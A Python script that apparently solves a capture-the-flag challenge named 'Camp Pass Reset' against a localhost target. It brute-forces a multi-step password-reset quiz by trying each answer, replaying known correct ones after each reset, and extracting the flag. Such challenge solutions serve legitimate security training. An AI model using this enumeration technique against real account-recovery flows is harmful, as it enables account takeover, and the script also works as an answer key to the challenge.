# /// script
# requires-python = ">=3.11"
# dependencies = [
#   "requests>=2.32.0",
# ]
# ///

from __future__ import annotations

import argparse
from dataclasses import dataclass
from html import unescape
import re
import sys
from urllib.parse import urljoin, urlparse

import requests

UUID_RE = re.compile(
    r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
    re.IGNORECASE,
)
FLAG_RE = re.compile(r"DCI\{[^}]+\}")
STEP_RE = re.compile(r"Checkpoint\s*<strong>(\d+)</strong>\s*of\s*<strong>(\d+)</strong>", re.IGNORECASE)
PROMPT_RE = re.compile(r"<h2>(.*?)</h2>", re.IGNORECASE | re.DOTALL)
SUBMIT_RE = re.compile(r'<input[^>]*type="submit"[^>]*value="([^"]*)"[^>]*>', re.IGNORECASE)


@dataclass
class PageState:
    prompt: str
    choices: list[str]
    step: int
    total_steps: int


def normalized_base(url: str) -> str:
    return url.rstrip("/") + "/"


def extract_uid(response: requests.Response) -> str:
    candidates = []
    location = response.headers.get("Location")
    if location:
        candidates.append(location)
        candidates.append(urlparse(location).path)
    candidates.append(response.text)

    for candidate in candidates:
        match = UUID_RE.search(candidate)
        if match:
            return match.group(0)
    raise RuntimeError("could not extract session uid from server response")


def parse_state(html: str) -> PageState | None:
    if FLAG_RE.search(html):
        return None

    step_match = STEP_RE.search(html)
    prompt_match = PROMPT_RE.search(html)
    choices = [unescape(choice) for choice in SUBMIT_RE.findall(html)]
    if not step_match or not prompt_match or not choices:
        raise RuntimeError("could not parse current checkpoint from server response")

    return PageState(
        prompt=unescape(prompt_match.group(1).strip()),
        choices=choices,
        step=int(step_match.group(1)),
        total_steps=int(step_match.group(2)),
    )


def create_session(client: requests.Session, base_url: str) -> str:
    response = client.post(urljoin(base_url, "sessions.html"), allow_redirects=False, timeout=10)
    if response.status_code not in {302, 303}:
        raise RuntimeError(f"session creation failed with HTTP {response.status_code}")
    return extract_uid(response)


def submit_answer(client: requests.Session, base_url: str, uid: str, answer: str) -> None:
    response = client.patch(
        urljoin(base_url, f"sessions/{uid}.html"),
        data={"commit": answer},
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code not in {302, 303}:
        raise RuntimeError(f"answer submission failed with HTTP {response.status_code}")


def fetch_page(client: requests.Session, base_url: str, uid: str) -> str:
    response = client.get(urljoin(base_url, f"sessions/{uid}"), timeout=10)
    response.raise_for_status()
    return response.text


def fetch_flag(client: requests.Session, base_url: str, uid: str) -> str | None:
    response_text = fetch_page(client, base_url, uid)
    match = FLAG_RE.search(response_text)
    return match.group(0) if match else None


def replay_prefix(client: requests.Session, base_url: str, uid: str, known_answers: list[str]) -> PageState:
    for answer in known_answers:
        submit_answer(client, base_url, uid, answer)

    state = parse_state(fetch_page(client, base_url, uid))
    if state is None:
        raise RuntimeError("expected another checkpoint while replaying known answers")
    return state


def solve(base_url: str, verbose: bool) -> str:
    client = requests.Session()
    client.headers.update({"User-Agent": "camp-pass-reset-solver/1.0"})

    uid = create_session(client, base_url)
    if verbose:
        print(f"[+] session uid: {uid}", file=sys.stderr)

    state = parse_state(fetch_page(client, base_url, uid))
    if state is None:
        flag = fetch_flag(client, base_url, uid)
        if flag is None:
            raise RuntimeError("expected recovery page or flag")
        return flag

    known_answers: list[str] = []
    total_steps = state.total_steps

    while len(known_answers) < total_steps:
        expected_step = len(known_answers) + 1
        if state.step != expected_step:
            raise RuntimeError(f"expected to be at checkpoint {expected_step}, got {state.step}")

        if verbose:
            print(f"[+] step {state.step}/{state.total_steps}: {state.prompt}", file=sys.stderr)

        found = False
        for index, choice in enumerate(state.choices):
            if verbose:
                print(f"    [-] trying {choice!r}", file=sys.stderr)

            submit_answer(client, base_url, uid, choice)
            page = fetch_page(client, base_url, uid)
            flag_match = FLAG_RE.search(page)
            if flag_match:
                known_answers.append(choice)
                if verbose:
                    print(f"    [+] final answer: {choice!r}", file=sys.stderr)
                return flag_match.group(0)

            next_state = parse_state(page)
            if next_state is None:
                raise RuntimeError("unexpected terminal page without a flag")

            if next_state.step == expected_step + 1:
                known_answers.append(choice)
                state = next_state
                found = True
                if verbose:
                    print(f"    [+] correct: {choice!r}", file=sys.stderr)
                break

            if next_state.step != 1:
                raise RuntimeError(
                    f"unexpected state after wrong answer attempt: checkpoint {next_state.step}"
                )

            if index != len(state.choices) - 1:
                state = replay_prefix(client, base_url, uid, known_answers)

        if not found:
            raise RuntimeError(f"could not find a valid answer for checkpoint {expected_step}")

    flag = fetch_flag(client, base_url, uid)
    if flag is None:
        raise RuntimeError("flag not found in final response")
    return flag


def main() -> int:
    parser = argparse.ArgumentParser(description="Solve the Camp Pass Reset challenge")
    parser.add_argument(
        "base_url",
        nargs="?",
        default="http://127.0.0.1:3000/",
        help="Challenge base URL, for example http://127.0.0.1:3000/",
    )
    parser.add_argument("-q", "--quiet", action="store_true", help="Only print the flag")
    args = parser.parse_args()

    try:
        flag = solve(normalized_base(args.base_url), verbose=not args.quiet)
    except requests.RequestException as exc:
        print(f"error: HTTP request failed: {exc}", file=sys.stderr)
        return 1
    except Exception as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 1

    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
